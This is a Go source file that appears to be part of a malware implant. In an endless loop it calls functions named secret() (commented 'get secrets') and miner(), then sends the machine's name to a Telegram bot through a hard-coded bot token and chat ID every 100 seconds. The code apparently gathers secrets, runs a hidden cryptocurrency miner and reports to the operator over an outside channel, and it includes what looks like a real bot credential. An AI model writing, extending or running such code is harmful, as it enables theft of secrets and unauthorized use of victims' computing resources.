package main


import(


"time"
"net/http"
"net/url"
"io/ioutil"
"fmt"
)



func bot(msg_to_bot string) {
 
 
 
         token := "9180321584:AAFZZSRVKx3W8VL71bs624PiltBfz7vGQHU"
         chatID := "7127446120"
 
          resp, err := http.PostForm("https://api.telegram.org/bot"+token+"/sendMessage", url.Values{
                  "chat_id": {chatID},
                  "text":    {msg_to_bot},
          })
 
          if err != nil {
                  return
          }
          defer resp.Body.Close()
 
          body, _ := ioutil.ReadAll(resp.Body)
          fmt.Println(string(body))
   
 
 }
 
 




func main(){


for {


secret() //get secrets



miner()



machine_name  := uname_n() 

bot("machine "   + machine_name + " listen ....")

//send name of the machine by bot



fmt.Println("sleep 100 sec .. to next round")

time.Sleep(100    * time.Second)



}

}




















